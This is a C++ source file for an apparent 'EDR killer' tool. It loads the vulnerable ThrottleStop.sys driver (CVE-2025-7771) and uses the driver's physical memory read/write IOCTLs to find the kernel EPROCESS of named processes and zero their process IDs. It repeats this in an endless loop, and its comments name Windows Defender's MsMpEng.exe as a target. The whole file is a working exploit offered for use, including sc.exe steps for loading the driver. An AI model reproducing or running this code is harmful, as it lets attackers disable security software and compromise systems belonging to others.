#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>

namespace {
    // ThrottleStop.sys (CVE-2025-7771) - arbitrary physical memory read/write.
    // Public PoC: https://github.com/enessakircolak/CVE-2025-7771 (src/ThrottleStop.cpp)
    //
    // The PoC demonstrates an LPE (SYSTEM token steal). We adapt its proven
    // physical-memory scan into a KILL: locate the target EPROCESS by matching
    // ImageFileName + PID in physical memory, then zero its UniqueProcessId
    // (EPROCESS + 0x1d0) to force termination.
    //
    // Device: \\.<service_name>. The operator creates the service first:
    //   sc.exe create <name> type=kernel start=demand binPath=<path\to\ThrottleStop.sys>
    //   sc.exe start <name>
    // The FIRST -proc argument is the service/device name; the rest are process names.
    //
    // IOCTLs (METHOD_BUFFERED):
    //   0x80006498 phys read : in = u64 phys addr, out = sz bytes
    //   0x8000649C phys write: in = { u64 physAddr, u64 value... } (8 + sz bytes)
    //
    // EPROCESS offsets are build-specific (from the PoC):
    constexpr uint32_t IOCTL_PHYS_MEM_READ  = 0x80006498;
    constexpr uint32_t IOCTL_PHYS_MEM_WRITE = 0x8000649C;
    constexpr uint32_t EPROC_PID   = 0x1d0;   // UniqueProcessId
    constexpr uint32_t EPROC_IMG   = 0x338;   // ImageFileName
    constexpr uint32_t FLINK_OFF   = EPROC_PID + 8; // ActiveProcessLinks.Flink (sanity check)
    constexpr uint64_t kFallbackStart = 0x100000000ULL;
    constexpr uint64_t kFallbackEnd   = 0x140000000ULL;

    struct PhysWriteInput { uint64_t physAddr; uint64_t value; };
    struct PhysRange      { uint64_t base; uint64_t size; };

    // ---- Physical memory map from the firmware ResourceMap (PoC verbatim) ----
    // CM_RESOURCE_LIST is a kernel (wdm.h) structure, not in user-mode Windows.h,
    // so we define the subset we need with the correct 4-byte packing. The _sizer
    // union member forces the per-descriptor stride to match the real structure
    // (LARGE_INTEGER + ULONG_PTR = 16 bytes on x64), so indexing stays correct.
    #pragma pack(push, 4)
    typedef struct _PM_PARTIAL {
        UCHAR  Type;               // 3 = Memory, 7 = MemoryLarge
        UCHAR  ShareDisposition;
        USHORT Flags;
        union {
            struct { LARGE_INTEGER Start; ULONG Length;   } Memory;
            struct { LARGE_INTEGER Start; ULONG Length40; } Memory40;
            struct { LARGE_INTEGER Start; ULONG Length48; } Memory48;
            struct { LARGE_INTEGER Start; ULONG Length64; } Memory64;
            struct { LARGE_INTEGER _a;    ULONG_PTR _b;   } _sizer;
        } u;
    } PM_PARTIAL;

    typedef struct _PM_PARTIAL_LIST {
        USHORT     Version;
        USHORT     Revision;
        ULONG      Count;
        PM_PARTIAL PartialDescriptors[1];
    } PM_PARTIAL_LIST;

    typedef struct _PM_FULL {
        LONG            InterfaceType;
        ULONG           BusNumber;
        PM_PARTIAL_LIST PartialResourceList;
    } PM_FULL;

    typedef struct _PM_RESOURCE_LIST {
        ULONG   Count;
        PM_FULL List[1];
    } PM_RESOURCE_LIST;
    #pragma pack(pop)

    #define PM_TYPE_MEMORY        3
    #define PM_TYPE_MEMORY_LARGE  7
    #define PM_MEM_LARGE_40  0x0200
    #define PM_MEM_LARGE_48  0x0400
    #define PM_MEM_LARGE_64  0x0800

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }

    std::wstring ToWide(const std::string& s) {
        if (s.empty()) return std::wstring();
        int n = MultiByteToWideChar(CP_ACP, 0, s.c_str(), (int)s.size(), nullptr, 0);
        std::wstring w((size_t)n, L'\0');
        MultiByteToWideChar(CP_ACP, 0, s.c_str(), (int)s.size(), &w[0], n);
        return w;
    }

    bool QueryPhysicalRanges(std::vector<PhysRange>& out) {
        HKEY hKey;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                L"HARDWARE\\RESOURCEMAP\\System Resources\\Physical Memory",
                0, KEY_READ, &hKey) != ERROR_SUCCESS)
            return false;

        DWORD size = 0;
        if (RegQueryValueExW(hKey, L".Translated", NULL, NULL, NULL, &size) != ERROR_SUCCESS || !size) {
            RegCloseKey(hKey);
            return false;
        }
        std::vector<BYTE> buf(size);
        LONG rc = RegQueryValueExW(hKey, L".Translated", NULL, NULL, buf.data(), &size);
        RegCloseKey(hKey);
        if (rc != ERROR_SUCCESS) return false;

        auto* list = reinterpret_cast<PM_RESOURCE_LIST*>(buf.data());
        if (list->Count == 0) return false;
        const PM_PARTIAL_LIST& part = list->List[0].PartialResourceList;

        for (ULONG p = 0; p < part.Count; p++) {
            const PM_PARTIAL& d = part.PartialDescriptors[p];
            uint64_t base = (uint64_t)d.u.Memory.Start.QuadPart;
            uint64_t len  = 0;
            if (d.Type == PM_TYPE_MEMORY) {
                len = d.u.Memory.Length;
            } else if (d.Type == PM_TYPE_MEMORY_LARGE) {
                if      (d.Flags & PM_MEM_LARGE_40) len = (uint64_t)d.u.Memory40.Length40 << 8;
                else if (d.Flags & PM_MEM_LARGE_48) len = (uint64_t)d.u.Memory48.Length48 << 16;
                else if (d.Flags & PM_MEM_LARGE_64) len = (uint64_t)d.u.Memory64.Length64 << 32;
                else continue;
            } else {
                continue;
            }
            if (len) out.push_back({ base, len });
        }
        return !out.empty();
    }

    bool PhysRead(HANDLE hDev, uint64_t pa, void* out, uint32_t sz) {
        DWORD r = 0;
        BOOL ok = DeviceIoControl(hDev, IOCTL_PHYS_MEM_READ,
            &pa, sizeof(pa), out, sz, &r, NULL);
        return ok && r == sz;
    }

    bool PhysWrite(HANDLE hDev, uint64_t pa, uint64_t value, uint32_t sz) {
        PhysWriteInput in = { pa, value };
        DWORD r = 0;
        return DeviceIoControl(hDev, IOCTL_PHYS_MEM_WRITE,
            &in, (DWORD)(sizeof(uint64_t) + sz),
            NULL, 0, &r, NULL) != FALSE;
    }

    // Build the 8-byte lowercase image-name pattern (first 8 chars of the name).
    void BuildNamePattern(const char* imageName, uint8_t pat8[8]) {
        for (int i = 0; i < 8; i++)
            pat8[i] = (uint8_t)std::tolower((unsigned char)imageName[i]);
    }

    // Case-insensitive first-8-byte ImageFileName match (robust to mixed-case names
    // such as "MsMpEng.exe"); the exact PID check below disambiguates collisions.
    bool NameMatches8(uint64_t v, const uint8_t pat8[8]) {
        uint8_t b[8];
        memcpy(b, &v, 8);
        for (int i = 0; i < 8; i++)
            if ((uint8_t)std::tolower((unsigned char)b[i]) != pat8[i])
                return false;
        return true;
    }

    // Scan [start, end) for an EPROCESS whose ImageFileName matches imageName and
    // whose UniqueProcessId == expectedPid. The EPROCESS body sits somewhere in the
    // 0x40..0x200 sub-page region (POOL_HEADER + OBJECT_HEADER blocks).
    uint64_t FindEprocByImageName(HANDLE hDev, uint64_t start, uint64_t end,
                                  const char* imageName, uint32_t expectedPid) {
        uint8_t pat8[8];
        BuildNamePattern(imageName, pat8);

        static const uint32_t kSubOffs[] = {
            0x040, 0x050, 0x060, 0x070, 0x080, 0x090, 0x0A0, 0x0B0,
            0x0C0, 0x0D0, 0x0E0, 0x0F0, 0x100, 0x110, 0x120, 0x130,
            0x140, 0x150, 0x160, 0x170, 0x180, 0x190, 0x1A0, 0x1B0,
            0x1C0, 0x1D0, 0x1E0, 0x1F0, 0x200
        };
        constexpr size_t kNumSubOffs = sizeof(kSubOffs) / sizeof(kSubOffs[0]);

        uint64_t pa = (end - 1) & ~0xFFFULL;
        while (pa >= start) {
            for (size_t i = 0; i < kNumSubOffs; i++) {
                uint64_t eprocPA = pa + kSubOffs[i];
                uint64_t imgPA   = eprocPA + EPROC_IMG;

                uint64_t v = 0;
                if (!PhysRead(hDev, imgPA, &v, 8)) continue;
                if (!NameMatches8(v, pat8)) continue;

                uint64_t pidVal = 0;
                if (!PhysRead(hDev, eprocPA + EPROC_PID, &pidVal, 8)) continue;
                if ((uint32_t)pidVal != expectedPid) continue;

                uint64_t flink = 0;
                if (!PhysRead(hDev, eprocPA + FLINK_OFF, &flink, 8)) continue;
                if ((flink >> 48) != 0xFFFFULL) continue;

                return eprocPA;
            }
            if (pa < 0x1000) break;
            pa -= 0x1000;
        }
        return 0;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
            #ifdef UNICODE
                int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
                if (sizeNeeded > 0) {
                    exeName.resize(sizeNeeded - 1);
                    WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
                }
            #else
                exeName = pe32.szExeFile;
            #endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& args) {
    if (args.size() < 2) {
        printf("Usage: %s -proc <service_name> <process_name1> [process_name2] ...\n");
        printf("  <service_name> = the name you created with sc.exe create (device \\\\.\\<service_name>)\n");
        return;
    }

    const std::string deviceName = args[0];
    std::vector<std::string> procNames(args.begin() + 1, args.end());

    std::wstring wdev = L"\\\\.\\" + ToWide(deviceName);
    HANDLE hDev = CreateFileW(wdev.c_str(), GENERIC_READ | GENERIC_WRITE,
                              FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open device \\\\.\\%s. Error: %lu\n", deviceName.c_str(), GetLastError());
        printf("    Is the service created (sc.exe create %s type=kernel start=demand binPath=<ThrottleStop.sys>) and started?\n",
               deviceName.c_str());
        return;
    }
    printf("[+] Connected to device \\\\.\\%s\n", deviceName.c_str());

    std::vector<PhysRange> ranges;
    if (!QueryPhysicalRanges(ranges)) {
        printf("[!] ResourceMap read failed, falling back to default range\n");
        ranges.push_back({ kFallbackStart, kFallbackEnd - kFallbackStart });
    }
    std::sort(ranges.begin(), ranges.end(),
              [](const PhysRange& a, const PhysRange& b) { return a.base > b.base; });
    printf("[i] Physical memory map: %zu range(s)\n", ranges.size());
    for (const auto& r : ranges)
        printf("    0x%012llX - 0x%012llX  (%llu MB)\n",
               (unsigned long long)r.base, (unsigned long long)(r.base + r.size),
               (unsigned long long)(r.size >> 20));

    printf("[+] Monitoring for processes to kill via physical EPROCESS patch...\n");

    while (true) {
        for (const auto& name : procNames) {
            std::vector<DWORD> pids = GetProcessPids({ name });
            for (DWORD pid : pids) {
                printf("[*] Scanning phys memory for EPROCESS \"%s\" (PID %lu)...\n",
                       name.c_str(), (unsigned long)pid);

                uint64_t eprocPA = 0;
                for (const auto& r : ranges) {
                    eprocPA = FindEprocByImageName(hDev, r.base, r.base + r.size, name.c_str(), pid);
                    if (eprocPA) break;
                }

                if (eprocPA) {
                    printf("[*] EPROCESS PA=0x%016llX found - zeroing UniqueProcessId to force terminate...\n",
                           (unsigned long long)eprocPA);
                    if (PhysWrite(hDev, eprocPA + EPROC_PID, 0, 8))
                        printf("[+] KILL: \"%s\" PID %lu terminated (UniqueProcessId zeroed at +0x%X)\n",
                               name.c_str(), (unsigned long)pid, EPROC_PID);
                    else
                        printf("[-] PhysWrite failed for \"%s\" PID %lu. Error: %lu\n",
                               name.c_str(), (unsigned long)pid, GetLastError());
                } else {
                    printf("[-] EPROCESS not found for \"%s\" PID %lu in scanned ranges\n",
                           name.c_str(), (unsigned long)pid);
                }
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 4) {
        printf("Usage: %s -proc <service_name> <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> args;
    for (int i = 2; i < argc; ++i) {
        args.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(args);
    return 0;
}
